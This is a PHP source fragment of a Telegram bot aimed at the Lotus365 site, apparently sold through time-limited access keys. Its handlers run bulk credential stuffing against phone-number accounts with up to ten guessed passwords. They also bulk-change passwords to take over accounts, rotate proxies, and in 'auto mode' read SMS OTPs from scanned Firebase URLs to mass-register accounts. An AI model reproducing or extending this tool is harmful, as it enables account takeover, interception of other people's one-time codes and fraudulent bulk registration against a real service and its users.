    if (in_array($text, ['/login', 'CHECK LOGIN', math_font('CHECK LOGIN')])) {
        handleLoginStart($uid, $chat_id); return;
    }
    if (in_array($text, ['/accounts', 'MY ACCOUNTS', math_font('MY ACCOUNTS')])) {
        clearState($uid); handleMyAccounts($uid, $chat_id); return;
    }
    if (in_array($text, ['/create', 'CREATE ACCOUNT', math_font('CREATE ACCOUNT')])) {
        handleCreateStart($uid, $chat_id); return;
    }
    if (in_array($text, ['/auto', 'AUTO MODE', math_font('AUTO MODE')])) {
        handleAutoStart($uid, $chat_id); return;
    }

    send_premium($chat_id, [['👇', null], [' USE THE BUTTONS BELOW.', null]], mainMenuKeyboard($uid));
}

function handleStart($uid, $name, $username, $chat_id) {
    ensureUser($uid, $name, $username);
    if (!checkForceJoin($uid, true)) { sendJoinPrompt($chat_id); return; }
    sendWelcome($chat_id, $uid, $name);
}

function sendWelcome($chat_id, $uid, $name) {
    clearState($uid);
    $ac = getAccountCount($uid);
    $pxCount = count(loadSavedProxies());
    $activePass = getUserCustomPassword($uid);
    $keyInfo = getUserActiveKey($uid);
    $keyText = $keyInfo
        ? ($keyInfo['key'] . " (" . $keyInfo['remaining'] . " LEFT)")
        : "NO ACTIVE KEY";

    $parts = [
        ['👋', null], [' WELCOME IMRAN9719 ⚡\n\n', null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['🤖', null], [' LOTUS365 REGISTER, LOGIN & PASS CHANGER' . "\n", null],
        ['🔑', null], [" KEY STATUS: $keyText\n", null],
        ['🌐', null], [" SAVED PROXIES: $pxCount\n", null],
        ['💼', null], [" YOUR ACCOUNTS: $ac\n", null],
        ['🔑', null], [" ACTIVE PASS: ", null], [$activePass, null, 'code'],
        ["\n\n━━━━━━━━━━━━━━━━━━\n\n", null],
        ['👇', null], [' TAP BELOW TO START ', null],
    ];
    send_premium($chat_id, $parts, mainMenuKeyboard($uid), false);
}

function handleCustomPassStart($uid, $chat_id) {
    $current = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_custom_pass']);
    send_premium($chat_id, [
        ['🛠️', null], [" SET PERSISTENT CUSTOM PASSWORD\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["CURRENT ACTIVE PASS: ", null], [$current, null, 'code'], ["\n\n", null],
        ["JO PASSWORD YAHAN BHEJOGE VO SAVE HO JAYEGA AUR HAR BAAR VAHI USE HOGA (JAB TAK TUM DUBARA CHANGE NA KARO).\n\n", null],
        ["DEFAULT PE RESET KARNE KE LIYE 'DEFAULT' LIKHEIN.", null],
    ], cancelKeyboard());
}

function handleCustomPassInput($uid, $chat_id, $text) {
    $raw = trim($text);
    if ($raw === '') {
        send_premium($chat_id, [['❌', null], [' PASSWORD KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $saved = setUserCustomPassword($uid, $raw);
    clearState($uid);
    send_premium($chat_id, [
        ['✅', null], [" CUSTOM PASSWORD SAVED!\n\n", null],
        ['🔑', null], [" ACTIVE PASS: ", null], [$saved, null, 'code'], ["\n", null],
        ["AB HAR BAAR YAHI PASSWORD USE HOGA.", null],
    ], mainMenuKeyboard($uid));
}

function handleChangePassStart($uid, $chat_id) {
    clearCpassCancelled($uid);
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_cpass_numbers']);
    send_premium($chat_id, [
        ['🔁', null], [" BULK CHANGE PASSWORD\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["1. NUMBERS PASTE KAREIN YA .TXT FILE BHEJEIN\n", null],
        ["2. BULK CURRENT PASSWORDS BHEJEIN (5-10 YA USSE KAM)\n", null],
        ["3. NEW PASSWORD BHEJEIN\n", null],
        ["4. BOT LIVE SCAN KARKE CHANGED & FAILED KI ALAG-ALAG FILE DEGA\n\n", null],
        ['🔑', null], [" ACTIVE PASS: ", null], [$activePass, null, 'code'], ["\n\n", null],
        ['📱', null], [" SEND NUMBERS OR .TXT FILE:", null],
    ], cancelKeyboard());
}

function handleChangePassNumbersInput($uid, $chat_id, $text) {
    $phones = extractPhonesFromText($text);
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' KOI VALID 10-DIGIT NUMBER NAHI MILA. RETRY YA FILE BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_cpass_old_bulk', 'phones' => $phones]);
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS LOADED!\n\n", null],
        ['🔑', null], [" AB BULK CURRENT PASSWORDS BHEJEIN (5-10 YA USSE KAM, HAR LINE ME EK YA COMMA SE SEPARATED):\n\n", null],
        ["ACTIVE/DEFAULT KE LIYE 'DEFAULT' LIKHEIN: ", null], [$activePass, null, 'code'],
    ], cancelKeyboard());
}

function handleChangePassFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING NUMBERS FROM FILE...", null]]);
    $phones = extractPhonesFromFile($fileId);
    if ($phones === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID 10-DIGIT NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_cpass_old_bulk', 'phones' => $phones]);
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS FOUND IN FILE!\n\n", null],
        ['🔑', null], [" AB BULK CURRENT PASSWORDS BHEJEIN (5-10 YA USSE KAM, HAR LINE ME EK YA COMMA SE SEPARATED):\n\n", null],
        ["ACTIVE/DEFAULT KE LIYE 'DEFAULT' LIKHEIN: ", null], [$activePass, null, 'code'],
    ], cancelKeyboard());
}

function handleChangePassOldBulkInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    if (empty($phones)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    $activePass = getUserCustomPassword($uid);
    $bulkPasswords = parseBulkPasswords($text, 10, $activePass);
    if (empty($bulkPasswords)) {
        send_premium($chat_id, [['❌', null], [' KAM SE KAM 1 CURRENT PASSWORD BHEJEIN (MAX 10):', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_cpass_new',
        'phones' => $phones,
        'bulk_passwords' => $bulkPasswords,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" " . count($bulkPasswords) . " CURRENT PASSWORD(S) SAVED!\n\n", null],
        ['🆕', null], [" AB NEW PASSWORD BHEJEIN JO SET KARNA HAI:", null],
    ], cancelKeyboard());
}

function handleChangePassNewInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    $bulkPasswords = $state['bulk_passwords'] ?? [];
    $newPass = trim($text);
    if ($newPass === '') {
        send_premium($chat_id, [['❌', null], [' NEW PASSWORD KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($phones) || empty($bulkPasswords)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    clearState($uid);
    runBulkChangePasswordScan($uid, $chat_id, $phones, $bulkPasswords, $newPass);
}

function handleLoginStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_login_numbers']);
    send_premium($chat_id, [
        ['🔐', null], [" LIVE LOGIN CHECKER (BULK PASS + FILE SUPPORT)\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["1. NUMBERS PASTE KAREIN YA .TXT FILE BHEJEIN (number | pass FORMAT BHI SUPPORTED)\n", null],
        ["2. PHIR BULK PASSWORDS BHEJEIN (HAR LINE ME EK YA COMMA SE SEPARATED, MAX 10)\n", null],
        ["3. BOT LIVE SCAN KARKE LOGGED IN & UNLOGIN (REASON KE SAATH) KI FILE DEGA\n\n", null],
        ['📱', null], [" SEND NUMBERS OR .TXT FILE:", null],
    ], cancelKeyboard());
}

function handleLoginNumbersInput($uid, $chat_id, $text) {
    $parsed = extractPhonePassPairsFromText($text);
    $phones = $parsed['phones'];
    $linePass = $parsed['line_pass'];
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' KOI VALID 10-DIGIT NUMBER NAHI MILA. RETRY YA FILE BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, [
        'step' => 'awaiting_login_password',
        'phones' => $phones,
        'line_pass' => $linePass,
    ]);
    $lpNote = count($linePass) > 0 ? ("\n📌 LINE PASSWORDS DETECTED: " . count($linePass) . "\n") : "\n";
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS LOADED!" . $lpNote . "\n", null],
        ['🔑', null], [" AB BULK PASSWORDS BHEJEIN (HAR LINE ME EK YA COMMA SE SEPARATED, MAX 10):\n", null],
        ["SAVED/DEFAULT PASS KE LIYE 'DEFAULT' LIKHEIN: ", null], [$activePass, null, 'code'],
    ], cancelKeyboard());
}

function handleLoginFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING NUMBERS & PASSWORDS FROM FILE...", null]]);
    $parsed = extractPhonePassPairsFromFile($fileId);
    if ($parsed === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    $phones = $parsed['phones'];
    $linePass = $parsed['line_pass'];
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID 10-DIGIT NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, [
        'step' => 'awaiting_login_password',
        'phones' => $phones,
        'line_pass' => $linePass,
    ]);
    $lpNote = count($linePass) > 0 ? ("\n📌 LINE PASSWORDS DETECTED: " . count($linePass) . "\n") : "\n";
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS FOUND IN FILE!" . $lpNote . "\n", null],
        ['🔑', null], [" AB BULK PASSWORDS BHEJEIN (HAR LINE ME EK YA COMMA SE SEPARATED, MAX 10):\n", null],
        ["SAVED/DEFAULT PASS KE LIYE 'DEFAULT' LIKHEIN: ", null], [$activePass, null, 'code'],
    ], cancelKeyboard());
}

function handleLoginPasswordInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    $linePass = is_array($state['line_pass'] ?? null) ? $state['line_pass'] : [];
    if (empty($phones)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    $activePass = getUserCustomPassword($uid);
    $bulkPasswords = parseBulkPasswords($text, 10, $activePass);
    if (empty($bulkPasswords)) {
        $bulkPasswords = [$activePass];
    }
    clearState($uid);
    runLiveLoginScan($uid, $chat_id, $phones, $bulkPasswords, $linePass);
}

function handleKeyPrompt($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_user_key']);
    send_premium($chat_id, [
        ['🔑', null], [" ENTER YOUR ACCESS KEY\n\n", null],
        [" APNI KEY YAHAN PASTE KAREIN (TIMER KEY ACTIVATE HONE PAR SHURU HOGA).", null],
    ], cancelKeyboard());
}

function handleUserKeyInput($uid, $chat_id, $text) {
    $res = redeemAccessKey($uid, $text);
    clearState($uid);
    if (empty($res['ok'])) {
        send_premium($chat_id, [['❌', null], [" " . $res['msg'], null]], mainMenuKeyboard($uid));
        return;
    }
    $e = $res['entry'];
    $expStr = ($e['expires_at'] !== null) ? date('Y-m-d H:i:s', (int)$e['expires_at']) : 'NEVER (UNLIMITED)';
    send_premium($chat_id, [
        ['✅', null], [" KEY ACTIVATED!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🔑', null], [" KEY: ", null], [$e['key'], null, 'code'], ["\n", null],
        ['⏳', null], [" VALIDITY: " . $e['duration_label'] . "\n", null],
        ['🕒', null], [" EXPIRES AT: $expStr\n", null],
        ['⚡', null], [" REMAINING: " . formatRemainingTime($e['expires_at']) . "\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function handleAdminGenKeyStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_gen_key']);
    send_premium($chat_id, [
        ['🔑', null], [" GENERATE CUSTOM KEY WITH TIME\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        [" FORMAT: <CUSTOM_KEY> <TIME>\n\n", null],
        [" EXAMPLES:\n", null],
        ["• VIP-IMRAN 24h\n", null],
        ["• TEST-USER 30m\n", null],
        ["• WEEKLY-PASS 7d\n", null],
        ["• AUTO 1h   (random key)\n", null],
        ["• GOLD-KEY unlimited\n\n", null],
        [" TIME UNITS: m (min), h (hour), d (day), w (week), unlimited", null],
    ], cancelKeyboard());
}

function handleAdminGenKeyInput($uid, $chat_id, $text) {
    $parts = preg_split('/\s+/', trim($text));
    if (count($parts) < 2) {
        send_premium($chat_id, [['❌', null], [" FORMAT GALAT HAI. EXAMPLE: VIP-USER 24h YA AUTO 1h", null]], cancelKeyboard());
        return;
    }
    $durationRaw = array_pop($parts);
    $customKey = implode('-', $parts);

    $created = createAccessKey($customKey, $durationRaw);
    clearState($uid);

    if (empty($created['ok'])) {
        send_premium($chat_id, [['❌', null], [" " . $created['error'], null]], mainMenuKeyboard($uid));
        return;
    }

    $e = $created['entry'];
    send_premium($chat_id, [
        ['✅', null], [" NEW KEY GENERATED!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🔑', null], [" KEY: ", null], [$e['key'], null, 'code'], ["\n", null],
        ['⏳', null], [" TIME LIMIT: " . $e['duration_label'] . "\n", null],
        [" (TIMER USER KE ACTIVATE KARNE PAR SHURU HOGA)\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function handleAdminListKeys($uid, $chat_id) {
    $db = getKeysDb();
    $now = time();
    $clean = [];
    foreach ($db as $code => $e) {
        if ($e['expires_at'] !== null && $now >= (int)$e['expires_at']) continue;
        $clean[$code] = $e;
    }
    saveKeysDb($clean);

    if (empty($clean)) {
        send_premium($chat_id, [['ℹ️', null], [" KOI ACTIVE KEY NAHI HAI.", null]], keySubMenuKeyboard($uid));
        return;
    }

    $lines = [];
    foreach ($clean as $code => $e) {
        $status = $e['assigned_to']
            ? ("USED BY " . $e['assigned_to'] . " | LEFT: " . formatRemainingTime($e['expires_at']))
            : ("UNUSED | TIME: " . $e['duration_label']);
        $lines[] = "• " . $code . " → " . $status;
    }
    send_premium($chat_id, [
        ['📋', null], [" ACTIVE KEYS (" . count($clean) . ")\n\n", null],
        [implode("\n", array_slice($lines, 0, 25)), null],
    ], keySubMenuKeyboard($uid));
}

function handleAdminDelKeyStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_del_key']);
    send_premium($chat_id, [
        ['🗑️', null], [" DELETE ACCESS KEY\n\n", null],
        [" JIS KEY KO DELETE KARNA HAI USKA NAAM BHEJEIN.", null],
    ], cancelKeyboard());
}

function handleAdminDelKeyInput($uid, $chat_id, $text) {
    $code = strtoupper(trim($text));
    $ok = deleteAccessKey($code);
    clearState($uid);
    if ($ok) {
        send_premium($chat_id, [['✅', null], [" KEY DELETED: ", null], [$code, null, 'code']], mainMenuKeyboard($uid));
    } else {
        send_premium($chat_id, [['❌', null], [" KEY NOT FOUND: ", null], [$code, null, 'code']], mainMenuKeyboard($uid));
    }
}

function handleMyAccounts($uid, $chat_id) {
    $map = loadAccountsMap($uid);
    writeAccountsMap($uid, $map);
    $count = count($map);
    if ($count === 0) {
        send_premium($chat_id, [
            ['❌', null], [" NO ACCOUNTS YET\n\n", null],
            ['🚀', null], [" CREATE YOUR FIRST ACCOUNT", null],
        ], mainMenuKeyboard($uid));
        return;
    }

    $lines = [];
    foreach ($map as $ph => $ps) {
        $lines[] = $ph . " | " . $ps;
    }
    $tmp = DATA_DIR . '/my_accounts_fmt_' . $uid . '_' . time() . '.txt';
    file_put_contents($tmp, implode("\n", $lines) . "\n");
    sendDocument($chat_id, $tmp, "📁 <b>Your Lotus365 Accounts ($count)</b>\n\nFormat: <code>number | password</code>");
    @unlink($tmp);
}

function handleCreateStart($uid, $chat_id) {
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step'=>'awaiting_phone']);
    send_premium($chat_id, [
        ['🚀', null], [" CREATE LOTUS365 ACCOUNT\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📱', null], [" SEND YOUR 10-DIGIT PHONE NUMBER:\n\n", null],
        ['⭐', null], [" EXAMPLE: ", null], ['9876543210', null, 'code'],
        ["\n\n🔑 PASSWORD: ", null], [$activePass, null, 'code'],
    ], cancelKeyboard());
}

function handlePhoneInput($uid, $chat_id, $phone) {
    $phone = preg_replace('/\D/', '', $phone);
    if (!preg_match('/^[6-9]\d{9}$/', $phone)) {
        send_premium($chat_id, [['❌', null], [' INVALID NUMBER. SEND 10 DIGIT:', null]], cancelKeyboard());
        return;
    }
    if (isPhoneRegistered($uid, $phone)) {
        send_premium($chat_id, [
            ['⚠️', null], [" ALREADY REGISTERED\n\n", null],
            [" THIS NUMBER IS ALREADY IN YOUR ACCOUNTS FILE.", null]
        ], mainMenuKeyboard($uid));
        clearState($uid);
        return;
    }

    send_premium($chat_id, [['⏳', null], [" OTP SENDING...", null]]);

    $px = getNextProxyFromPool();
    $ch = buildLotusSendOtpHandle($phone, $px);
    $r = curl_exec($ch); $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    $j = json_decode((string)$r, true);

    if (!isOtpSentSuccess($code, $r, $j)) {
        send_premium($chat_id, [['❌', null], [' OTP SEND FAILED. TRY AGAIN.', null]], mainMenuKeyboard($uid));
        clearState($uid);
        return;
    }
    setState($uid, ['step'=>'awaiting_otp', 'phone'=>$phone, 'proxy'=>$px]);
    send_premium($chat_id, [
        ['✅', null], [" OTP SENT TO ", null], ['+91' . $phone, null, 'code'],
        ["\n\n⭐ ", null], [" ENTER OTP FROM SMS:\n", null],
        [' FORMAT: "Your OTP is XXXXXX"', null],
    ], cancelKeyboard());
}

function handleOtpInput($uid, $chat_id, $otp) {
    $state = getState($uid);
    if (!$state || empty($state['phone'])) {
        send_premium($chat_id, [['SESSION EXPIRED.', null]], mainMenuKeyboard($uid)); return;
    }
    $otp = preg_replace('/\D/', '', $otp);
    if (!preg_match('/^\d{6}$/', $otp)) {
        send_premium($chat_id, [['❌', null], [' INVALID OTP. SEND 6 DIGITS.', null]], cancelKeyboard());
        return;
    }
    $phone = $state['phone'];
    $px = $state['proxy'] ?? getNextProxyFromPool();
    $activePass = getUserCustomPassword($uid);
    send_premium($chat_id, [['🔄', null], [" REGISTERING...", null]]);

    $ch = buildLotusRegisterHandle($phone, $otp, $activePass, $px);
    $r = curl_exec($ch); $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    $j = json_decode((string)$r, true);
    $userId = is_array($j) ? ($j['data']['userid'] ?? ($j['data']['user_id'] ?? ($j['userid'] ?? ($j['user_id'] ?? null)))) : null;
    $okReg = isRegisterSuccessResponse($code, $r, $j);

    clearState($uid);

    if ($okReg) {
        $regUid = $userId ?: $phone;
        saveAccount($uid, $phone, $regUid, $activePass);
        recordIdProxyLogin($uid, (string)$regUid, $px);
        logAccount($phone, $regUid, $uid, $activePass, formatProxyLabelForLog($px));
        $ac = getAccountCount($uid);
        send_premium($chat_id, [
            ['✅', null], [" ACCOUNT CREATED (SUCCESS)!\n\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📱', null], [" PHONE: ", null], [$phone, null, 'code'], ["\n", null],
            ['🔑', null], [" PASSWORD: ", null], [$activePass, null, 'code'], ["\n", null],
            ['🆔', null], [" USER ID: ", null], [$regUid, null, 'code'], ["\n", null],
            ["━━━━━━━━━━━━━━━━━━\n\n", null],
            ['💼', null], [" TOTAL ACCOUNTS: $ac\n\n", null],
            ['👇', null], [" USE 'ACC' -> 'MY ACCOUNTS' TO DOWNLOAD THE FILE", null],
        ], mainMenuKeyboard($uid));
    } else {
        send_premium($chat_id, [
            ['❌', null], [" REJECT (REGISTRATION FAILED)\n\n", null],
            [' WRONG OTP OR EXPIRED. TRY /create AGAIN.', null]
        ], mainMenuKeyboard($uid));
    }
}

function handleAutoStart($uid, $chat_id) {
    clearCpassCancelled($uid);
    $activePass = getUserCustomPassword($uid);
    $pxCount = count(loadSavedProxies());
    setState($uid, ['step'=>'awaiting_fb_url']);
    send_premium($chat_id, [
        ['⚙️', null], [" LOTUS365 AUTO REGISTER (UNLIMITED)\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['🔑', null], [" ACTIVE PASS: ", null], [$activePass, null, 'code'], ["\n", null],
        ['🌐', null], [" SAVED PROXIES: $pxCount\n\n", null],
        ['❓', null], [" HOW IT WORKS:\n", null],
        ["1. SEND .TXT FILE (1K+ URLs OK) OR PASTE LINKS\n2. BOT SCANS ALL FIREBASE FAST (2S LIVE UPDATE)\n3. WAVE PIPELINE: 12 NUMBERS OTP + PICHLE WAVE REGISTER\n4. READS 6-DIGIT OTP & REGISTERS LIVE\n\n", null],
        ['🔗', null], [" SEND FIREBASE FILE OR PASTE URLs:", null],
    ], cancelKeyboard());
}

function startAutoScanWithUrls($uid, $chat_id, $valid_urls) {
    clearCpassCancelled($uid);
    clearState($uid);
    $scan = send_premium($chat_id, [
        ['⚡', null], [" LIVE FIREBASE SCAN [⏱ 00:00] — EVERY 2S\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📌', null], [" SCANNED: 0/" . count($valid_urls) . " | ⏱ 0s\n", null],
        ['🟢', null], [" WORKING: 0 | ", null],
        ['🔴', null], [" FAILED: 0\n", null],
        ['📱', null], [" DEVICES FOUND: 0\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🔄', null], [" STAGE: STARTING...", null],
    ], cancelKeyboard());
    $scan_msg_id = $scan['result']['message_id'] ?? null;
    runAutoFlow($uid, $chat_id, $valid_urls, $scan_msg_id);
}

function handleFbUrlInput($uid, $chat_id, $text) {
    $valid_urls = extractFirebaseUrlsFromText($text);
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FILE OR RETRY:', null]], cancelKeyboard());
        return;
    }
    startAutoScanWithUrls($uid, $chat_id, $valid_urls);
}

function handleFbFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING FILE & EXTRACTING FIREBASE URLs...", null]]);
    $valid_urls = extractFirebaseUrlsFromFile($fileId);
    if ($valid_urls === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' NO VALID FIREBASE URLs FOUND IN FILE.', null]], cancelKeyboard());
        return;
    }
    startAutoScanWithUrls($uid, $chat_id, $valid_urls);
}
